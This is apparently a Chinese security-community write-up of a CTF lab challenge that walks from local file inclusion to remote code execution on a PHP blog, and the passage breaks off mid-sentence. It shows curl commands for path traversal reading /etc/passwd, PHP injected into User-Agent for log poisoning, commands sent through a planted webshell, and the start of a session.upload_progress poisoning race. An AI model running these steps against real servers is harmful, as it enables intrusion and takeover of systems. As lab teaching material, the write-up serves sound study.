---
title: xben系列靶场-LFI到RCE（文件投毒）
url: https://xz.aliyun.com/news/93538
source: 先知安全技术社区
date: 2026-11-30
fetch_date: 2026-12-01T18:15:28.404113
---

# xben系列靶场-LFI到RCE（文件投毒）

[先知社区](/)[文章](/news)[视频](/course)[众测](/vuln)[赛事](/ctf)[技能](/skills)[墨白](/mobai)[活动](/events)[名人堂](/hof)[积分商城](/points-mall)

[写文章](/write)

点赞

收藏

打赏

复制链接

有用收藏打赏分享

# xben系列靶场-LFI到RCE（文件投毒）

[![](/images/default-avatar.png)luther](/users/150365)·2026-11-30 19:34·12 分钟·86·四川·漏洞分析

这里使用的是xben系列061关作为学习的目标 环境拓扑 用户 (攻击者) └── 64.90.0.172:22635 — Apache/2.4.54 (Debian) + PHP/7.4.33 (Encoder64 Blog) ├── GET /index.php?page=N 文章列表（读取 posts.json 分页渲染） ├── GET /post.php?id=&lt;file&gt; …

**这里使用的是xben系列061关作为学习的目标**

## **环境拓扑**

```
用户 (攻击者)
 └── 64.90.0.172:22635 — Apache/2.4.54 (Debian) + PHP/7.4.33  (Encoder64 Blog)
       ├── GET  /index.php?page=N        文章列表（读取 posts.json 分页渲染）
       ├── GET  /post.php?id=<file>      ★ LFI 入口：include("posts/" . $_GET['id'])
       ├── GET  /about.php               静态页
       ├── POST /contact.php             联系表单（name/email/message 未转义回显 → 反射型XSS）
       │
       └── 容器内文件系统 (/var/www/html, 权限 0777，owner www-data)
             ├── posts/                 6 篇文章模板（EternalBlue.php ...）
             ├── include/               导航栏/侧边栏
             ├── posts.json             文章元数据（post_url → 传给 id）
             ├── /var/log/apache2/access.log   ← 日志投毒点（Apache combined，会转义引号）
             ├── /tmp/sess_<PHPSESSID>        ← session.upload_progress 投毒点（最终采用）
             └── /FLAG.php                    ★ 目标 flag（注意是 .php 不是 .txt）
```

---

## **第一步：信息收集**

### **1.1 基础指纹**

```
# 首页响应头
curl -s -i http://64.90.0.172:22635/
```

结果：

```
HTTP/1.1 200 OK
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
​
<title>Encoder64 Blog</title>
```

→ Apache + PHP 7.4.33，`expose_php=On` 泄露版本。极简博客。

![](https://xzfile.aliyuncs.com/2026/11/30/1922/db56a7dd-bb68-467a-93c8-19cb7795e34d.png)

### **1.2 路径 / 参数枚举**

从首页文章卡片的链接发现文章详情走的是**文件名参数**：

```
curl -s http://64.90.0.172:22635/ | grep -iE "post.php|href"
```

结果（节选）：

```
<a href="post.php?id=EternalBlue.php" class="btn btn-primary">Read More →</a>
```

`id=EternalBlue.php` —— `id` 直接就是一个**文件名**，且交给 `post.php` 动态加载。这是非常强的「文件包含」气味，列为头号攻击面。

各入口梳理：

| **路由** | **作用** | **输入点** |
| --- | --- | --- |
| `/index.php?page=N` | 文章列表分页 | `page` |
| `/post.php?id=<file>` | 文章详情（**动态包含**） | `id`（文件名） |
| `/about.php` | 静态页 | — |
| `/contact.php` | 联系表单（POST） | `name`/`email`/`message` |

### **1.3 直接验证一次文件读取**

```
curl -s 'http://64.90.0.172:22635/post.php?id=../../../../etc/passwd'
```

结果：

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/usr/sbin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
```

→ **目录穿越 + 任意文件读取成立（LFI）**。

![](https://xzfile.aliyuncs.com/2026/11/30/1925/b78a03be-a908-4fea-8d5c-460e10b71cab.png)

---

## **第二步：LFI 语义定性与逻辑逆推**

能读文件 ≠ 能执行代码。需要先搞清三件事：`include` 是否执行 PHP？路径如何拼接？有没有前置校验？

### **2.1 判定 include 执行语义**

喂一个「只有执行才会不同」的输入——应用自己的 `index.php`：

```
curl -s 'http://64.90.0.172:22635/post.php?id=../index.php'
```

结果：返回的是**被渲染的完整首页**（`Welcome to Encoder64 Blog!`），而不是 `<?php ...` 源码。

→ 说明包含点会把目标文件当 **PHP 执行**，这是后续「文件投毒 → RCE」的根本前提。

![](https://xzfile.aliyuncs.com/2026/11/30/1926/30bde888-924d-4132-9cf1-dd0b22f8f171.png)

### **2.2 黑盒行为矩阵**

为一次性判定「路径拼接方式 + 是否存在前置闸门 + wrapper 能否使用」，构造对照输入：

![](https://xzfile.aliyuncs.com/2026/11/30/1927/b783b195-3b18-4139-9bf3-70fec098e064.png)

```
# 脚本对以下 id 逐一请求并记录长度/特征（节选）
# id 取值                        响应长度   现象
# (无 id) / 空                    5304      模板页
# EternalBlue.php                 7322      正常文章
# ../index.php                    14492     index.php 被执行
# ../../../../etc/passwd          6226      读到 /etc/passwd
# /etc/passwd (绝对)              5326      Post not found
# file:///etc/passwd              5326      Post not found
# php://filter/.../etc/passwd     5326      Post not found
# data://text/plain,<?php ...>    5326      Post not found
# posts/../index.php              5326      Post not found   ← 关键
# ../../../../var/log/apache2/access.log   0     EMPTY(parse error)
```

从差异读出三条结论：

* **有** `posts/` **前缀**：`../index.php` 成功、而 `posts/../index.php` 失败。因为内部若是 `include("posts/".$id)`，后者会拼成 `posts/posts/../index.php → posts/index.php`（不存在）。✓
* **有** `file_exists` **前置闸门**：`/etc/passwd`（绝对）、`file://`、`php://`、`data://` 全部 “not found”。`file_exists("posts/".$id)` 把 wrapper 当普通路径 stat，恒为 false，**根本到不了 include**。✓
* **两套 not found 分支**：文件不存在时首行是 `<p>Post not found.</p>`（5326）；文件存在但输出为空时首行空白（5304）。✓

### **2.3 源码获取与验证**

通过后文拿到的命令执行，回读 `post.php` 源码交叉验证上面所有推断：

```
# 经 webshell 读取
curl -s 'http://64.90.0.172:22635/sh061.php?x=cat /var/www/html/post.php'
```

结果：

```
<?php
error_reporting(0);                             // 隐藏报错
$post_id = $_GET['id'];
$posts_path = "posts/";
$file_to_include = $posts_path . $post_id;      // ← 前缀拼接（印证 2.2）
if (file_exists($file_to_include)) {            // ← 前置闸门（印证 2.2）
    include($file_to_include);                  // ← 危险点：LFI + 可执行
} else {
    echo "<p>Post not found.</p>";              // ← 5326 首行来源
}
?>
<!DOCTYPE html> ... <!-- 模板始终渲染，用 $post_title/$post_content -->
```

![](https://xzfile.aliyuncs.com/2026/11/30/1928/80290a99-a195-4a61-a2a8-958a6a39825f.png)

**结论**：`include("posts/".$_GET['id'])`，`file_exists()` 只判断存在性、无规范化/无白名单/无目录约束；且 include 会执行 PHP。攻击面被收敛为：**只有真实落盘文件能被包含**。

---

## **第三步：从 LFI 到 RCE 的路线探索**

### **3.1 路线 A：**`php://filter` **伪协议 —— 失败**

```
curl -s 'http://64.90.0.172:22635/post.php?id=php://filter/convert.base64-encode/resource=../../../../etc/passwd'
```

结果：`Post not found.`

根因：`file_exists("posts/php://filter/...")` 恒为 false，**在 include 之前就被拦下**（与 `allow_url_include` 取值无关）。→ wrapper 路线被结构性封死。❌

### **3.2 路线 B：**`access.log` **日志投毒 —— 可行但有「引号陷阱」**

向 User-Agent 注入 PHP，写进 Apache 访问日志，再用 LFI 包含执行。

先看 PHP 运行时（决定可行性）：

```
curl -s 'http://64.90.0.172:22635/sh061.php?x=php -i | grep -iE "allow_url|disable_functions|open_basedir|session"'
```

结果（关键项）：

```
allow_url_include                => Off
disable_functions                => no value      # system/exec 全部可用
open_basedir                     => no value      # 可读全盘
session.save_path                => no value      # 默认 /tmp
session.upload_progress.enabled  => On
session.upload_progress.cleanup  => On
```

**无引号 payload 试验：**

```
curl -A '<?php echo 6*7; ?>' http://64.90.0.172:22635/index.php
curl -s 'http://64.90.0.172:22635/post.php?id=../../../../var/log/apache2/access.log'
```

结果：日志行里 payload 被替换成执行结果 `42`：

```
... "GET / HTTP/1.1" 200 9412 "-" "42"
```

→ 日志投毒**确实可行**。

**但带引号会挂**：`

```
curl -A '<?php echo "QUOTED"; ?>' http://64.90.0.172:22635/index.php
curl -s 'http://64.90.0.172:22635/post.php?id=../../../../var/log/apache2/access.log'
# → 响应 0 字节
```

直接 `cat` 原始日志看原因：

```
curl -s 'http://64.90.0.172:22635/sh061.php?x=grep -aE "6\*7|QUOTED" /var/log/apache2/access.log'
```

结果：

```
... "GET /index.php HTTP/1.1" 200 9412 "-" "<?php echo 6*7; ?>"
... "GET /index.php HTTP/1.1" 200 9412 "-" "<?php echo \"QUOTED\"; ?>"   ← 引号被转义
```

`php -l` 复现：

```
printf '<?php echo \"X\"; ?>' | php -l
# PHP Parse error: syntax error, unexpected token "\" on line 1
```

→ Apache `combined` 格式把 `"` 转义为 `\"`，落盘后触发**整文件 E\_PARSE**，`include` 编译失败 → 0 字节（`error_reporting(0)` 压不住编译期致命错误）。且**一条坏行污染整个日志**。可行但脆弱。△

![](https://xzfile.aliyuncs.com/2026/11/30/1929/85a2a4c7-643d-4feb-b768-e4c26fbd69f9.png)

### **3.3 路线 C：**`session.upload_progress` **会话文件投毒 —— 采用**

PHP 的「上传进度」机制会把 multipart 上传的**文件名**经 `session.serialize_handler=php` **序列化直接写盘**到 `/tmp/sess_<sid>`，不经过 Apache 转义。把文件名设为 PHP 代码，再 LFI 包含 `sess_` 文件即可执行。

实测会话文件上传结束会被 `cleanup=On` 清成 0 字节：

```
curl -s 'http://64.90.0.172:22635/sh061.php?x=ls -la /tmp/sess_*'
# -rw------- 1 www-data www-data 0 ... /tmp/sess_fixtarget061abc
```

→ 必须在**上传进行中**并发 include（竞态）。

![](https://xzfile.aliyuncs.com/2026/11/30/1930/56561cf9-c7c5-44bc-9807-fe6de4855ca6.png)

---

## **第四步：构造** `session.upload_progress` **投毒 Payload**

思路：固定 `PHPSESSID` + **慢速** multipart 上传（保持“上传中”状态），另一线程高频 LFI 包含会话文件。

* 表单必须有字段 `PHP_SESSION_UPLOAD_PROGRESS`（默认名），PHP 才启用进度跟踪；
* 文件...